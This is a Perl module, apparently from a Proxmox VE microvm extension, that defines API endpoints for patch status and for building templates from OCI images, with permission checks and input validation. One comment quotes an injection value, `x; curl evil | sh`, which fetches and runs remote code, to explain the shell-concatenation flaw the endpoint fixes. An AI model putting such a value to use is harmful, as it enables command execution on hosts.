package PVE::MicroVM::Proxmod;

use strict;
use warnings;

use PVE::RESTHandler;
use PVE::JSONSchema qw(get_standard_option);
use PVE::RPCEnvironment;
use PVE::Tools;

use base qw(PVE::RESTHandler);

# pve-microvm's proxmod extension: the API half.
#
# This module is loaded by Proxmod::Backend from inside a running pvedaemon or
# pveproxy, which is the only place it is ever loaded — so a compile-time
# dependency on PVE::RESTHandler is fine here, as it is in proxmod's own
# reference extension.
#
# What is deliberately NOT here: the command builder. That is
# PVE::QemuServer::MicroVM, shipped to /usr/share/perl5/PVE/QemuServer/, and it
# is reached through a patch on QemuServer.pm rather than through a proxmod
# seam. Proxmod::API::_wrapper calls the original sub unconditionally, so a hook
# can refuse a call or observe one but cannot *replace* one — and replacing
# config_to_command is the entire point of pve-microvm. See
# patches/75-microvm-delegate.conf.

our $VERSION = '0.4.0';

# The patches this extension ships, and the file each one edits.
#
# Duplicated from patches/*.conf on purpose: the daemon must be able to answer
# "is the delegation actually in place" without parsing spec files that carry
# comments JSON::PP will not eat. tests/run-tests.sh asserts this table and the
# shipped specs agree, which is what makes the duplication safe.
my $PATCHES = [
    { id => 'microvm-machine-pattern',  target => '/usr/share/perl5/PVE/QemuServer/Machine.pm' },
    { id => 'microvm-base-type',        target => '/usr/share/perl5/PVE/QemuServer/Machine.pm' },
    { id => 'microvm-machine-flags',    target => '/usr/share/perl5/PVE/QemuServer/Machine.pm' },
    { id => 'microvm-no-pve-version',   target => '/usr/share/perl5/PVE/QemuServer/Machine.pm' },
    { id => 'microvm-use-module',       target => '/usr/share/perl5/PVE/QemuServer.pm' },
    { id => 'microvm-delegate',         target => '/usr/share/perl5/PVE/QemuServer.pm' },
];

my $TEMPLATE_TOOL = '/usr/bin/pve-microvm-template';

sub proxmod_register {
    my ($api) = @_;

    # /nodes/{node}/proxmod/microvm — the path comes from the manifest's id,
    # not from us.
    $api->mount(scope => 'node', subclass => __PACKAGE__);

    _register_index($api);
    _register_status($api);
    _register_template($api);

    return;
}

sub _register_index {
    my ($api) = @_;

    $api->add_method(
        class => __PACKAGE__,
        name => 'index',
        path => '',
        method => 'GET',
        permissions => { user => 'all' },
        description => 'Index of the pve-microvm extension.',
        parameters => {
            additionalProperties => 0,
            properties => {
                node => get_standard_option('pve-node'),
            },
        },
        returns => {
            type => 'array',
            items => {
                type => 'object',
                properties => { subdir => { type => 'string' } },
            },
            links => [{ rel => 'child', href => '{subdir}' }],
        },
        code => sub {
            return [{ subdir => 'status' }, { subdir => 'template' }];
        },
    );

    return;
}

sub _register_status {
    my ($api) = @_;

    $api->add_method(
        class => __PACKAGE__,
        name => 'status',
        path => 'status',
        method => 'GET',
        permissions => {
            check => ['perm', '/nodes/{node}', ['Sys.Audit']],
        },
        description => 'Whether this node is actually carrying microvm support.',
        parameters => {
            additionalProperties => 0,
            properties => {
                node => get_standard_option('pve-node'),
            },
        },
        returns => {
            type => 'object',
            properties => {
                node => { type => 'string' },
                healthy => {
                    type => 'boolean',
                    description => 'Every patch is present and the builder is loaded here.',
                },
                module_loaded => {
                    type => 'boolean',
                    description => 'PVE::QemuServer::MicroVM is loaded in the process that'
                        . ' answered this request.',
                },
                module_version => { type => 'string', optional => 1 },
                extension_version => { type => 'string' },
                patches => {
                    type => 'array',
                    items => {
                        type => 'object',
                        properties => {
                            id => { type => 'string' },
                            target => { type => 'string' },
                            present => { type => 'boolean' },
                        },
                    },
                },
            },
        },
        code => sub {
            my ($param) = @_;

            my @patches;
            my $all_present = 1;
            for my $p (@$PATCHES) {
                my $present = _carries_marker($p->{target}, $p->{id});
                $all_present = 0 if !$present;
                push @patches, {
                    id => $p->{id},
                    target => $p->{target},
                    present => $present ? 1 : 0,
                };
            }

            # The question worth asking is not "would a fresh perl load it" but
            # "is it loaded in the process serving VM starts right now". A
            # patch applied after pvedaemon started is on disk and not in
            # memory, and this is the only check that tells them apart.
            my $loaded = exists $INC{'PVE/QemuServer/MicroVM.pm'} ? 1 : 0;

            my $mod_version;
            if ($loaded) {
                no strict 'refs';
                $mod_version = ${'PVE::QemuServer::MicroVM::VERSION'};
            }

            return {
                node => $param->{node},
                healthy => ($all_present && $loaded) ? 1 : 0,
                module_loaded => $loaded,
                (defined $mod_version ? (module_version => "$mod_version") : ()),
                extension_version => $VERSION,
                patches => \@patches,
            };
        },
    );

    return;
}

sub _register_template {
    my ($api) = @_;

    $api->add_method(
        class => __PACKAGE__,
        name => 'template',
        path => 'template',
        method => 'POST',
        # pveproxy runs as www-data and cannot pull images or create VMs.
        # protected forwards the whole request to pvedaemon, which runs as root.
        protected => 1,
        # Sys.Modify covers running a node-level build; VM.Allocate covers the
        # VM it creates. Requiring only the first would let a node operator with
        # no VM rights allocate a guest, which is not a distinction to blur.
        permissions => {
            check => [
                'and',
                ['perm', '/nodes/{node}', ['Sys.Modify']],
                ['perm', '/vms', ['VM.Allocate']],
            ],
        },
        description => 'Build a microvm template from an OCI image. Returns a task UPID.',
        parameters => {
            additionalProperties => 0,
            properties => {
                node => get_standard_option('pve-node'),
                vmid => get_standard_option('pve-vmid', { optional => 1 }),
                # Every pattern below forbids a leading '-'. The command is run
                # through PVE::Tools::run_command with a LIST, so a shell never
                # sees these values and quoting is not the risk; a value that
                # starts with a dash being read by the tool as a FLAG is.
                image => {
                    type => 'string',
                    description => 'OCI image reference, e.g. debian:trixie-slim.',
                    pattern => '^[A-Za-z0-9][A-Za-z0-9._:/@-]*$',
                    maxLength => 255,
                    optional => 1,
                },
                name => {
                    type => 'string',
                    description => 'Template name.',
                    format => 'dns-name',
                    maxLength => 63,
                    optional => 1,
                },
                storage => get_standard_option('pve-storage-id', { optional => 1 }),
                memory => {
                    type => 'integer',
                    description => 'Memory in MiB.',
                    minimum => 64,
                    maximum => 65536,
                    optional => 1,
                },
                cores => {
                    type => 'integer',
                    description => 'CPU cores.',
                    minimum => 1,
                    maximum => 128,
                    optional => 1,
                },
                disksize => {
                    type => 'string',
                    description => 'Disk size, e.g. 2G.',
                    pattern => '^[0-9]+[KMGTkmgt]?$',
                    maxLength => 16,
                    optional => 1,
                },
                profile => {
                    type => 'string',
                    description => 'Package set to install into the image.',
                    enum => ['minimal', 'standard', 'full'],
                    optional => 1,
                },
                bridge => {
                    type => 'string',
                    description => 'Network bridge.',
                    pattern => '^[A-Za-z][A-Za-z0-9_.]{0,14}$',
                    optional => 1,
                },
            },
        },
        returns => { type => 'string' },
        code => sub {
            my ($param) = @_;

            die "$TEMPLATE_TOOL is not installed on this node\n" if !-x $TEMPLATE_TOOL;

            my $rpcenv = PVE::RPCEnvironment::get();
            my $authuser = $rpcenv->get_user();

            # Built as a list, never as a string. This is the whole reason the
            # endpoint exists: the UI used to concatenate these values into a
            # shell command and open it in a root console, so an OCI image name
            # of `x; curl evil | sh` was command execution by construction.
            my $cmd = [$TEMPLATE_TOOL];
            my %flag = (
                image => '--image',
                vmid => '--vmid',
                name => '--name',
                storage => '--storage',
                memory => '--memory',
                cores => '--cores',
                disksize => '--disk-size',
                profile => '--profile',
                bridge => '--bridge',
            );
            for my $key (sort keys %flag) {
                next if !defined $param->{$key};
                push @$cmd, $flag{$key}, "$param->{$key}";
            }

            # Pulling and unpacking an OCI image takes minutes. Each daemon has
            # only a handful of worker processes, so anything this slow must
            # fork or it blocks unrelated API requests for the duration.
            my $worker = sub {
                # pvedaemon runs under -T. $param came from the schema above and
                # is untainted; PATH is not, so it is set explicitly here.
                local $ENV{PATH} = '/sbin:/bin:/usr/sbin:/usr/bin';

                print "building microvm template on $param->{node}\n";
                PVE::Tools::run_command(
                    $cmd,
                    outfunc => sub { print "$_[0]\n" },
                    errfunc => sub { print STDERR "$_[0]\n" },
                );
                print "microvm template complete\n";
                return;
            };

            return $rpcenv->fork_worker(
                'microvmtemplate', $param->{vmid} // '', $authuser, $worker);
        },
    );

    return;
}

# Is proxmod's own marker for this patch present in the target? Cheaper and
# more direct than reading proxmod's state database, and it answers about the
# file rather than about what proxmod last recorded doing to it.
sub _carries_marker {
    my ($path, $id) = @_;

    open(my $fh, '<', $path) or return 0;
    my $found = 0;
    while (my $line = <$fh>) {
        next if index($line, "proxmod:begin $id") < 0;
        $found = 1;
        last;
    }
    close($fh);

    return $found;
}

1;
